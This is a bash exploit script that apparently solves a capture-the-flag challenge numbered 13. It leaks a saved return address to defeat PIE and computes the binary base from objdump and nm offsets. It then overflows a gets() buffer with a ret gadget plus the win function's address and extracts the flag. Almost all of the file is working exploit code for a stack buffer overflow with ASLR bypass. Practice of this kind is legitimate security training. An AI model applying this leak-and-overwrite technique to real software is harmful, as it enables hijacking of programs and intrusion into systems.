#!/usr/bin/env bash
# 13 PIE leak from a Kali terminal: item 5 is the saved return address; objdump gives its offset in main,
# so base = leak - offset. Then gets() overflow with ret + win (ROPgadget/nm offsets + base).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=13; cd ../public/$N
p64() { perl -e 'print pack("Q<", hex($ARGV[0]))' "$1"; }       # 8-byte little-endian
site=$(objdump -d chall | grep -A1 'call.*<vuln>' | tail -1 | awk '{print $1}' | tr -d ':')
win=$(nm chall | awk '$3=="win"{print $1}')
ret=$(ROPgadget --binary chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"
echo 5 >&$OUT; read -t 5 -r line <&$IN; echo "[*] $line"
leak=${line##*= }; base=$(( leak - 0x$site ))
printf '[*] return site 0x%s -> PIE base 0x%x\n' "$site" $base
{ printf 'A%.0s' {1..72}; p64 $(printf %x $(( base + ret ))); p64 $(printf %x $(( base + 0x$win ))); echo; } >&$OUT
timeout 3 cat <&$IN | tee /tmp/o$N || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
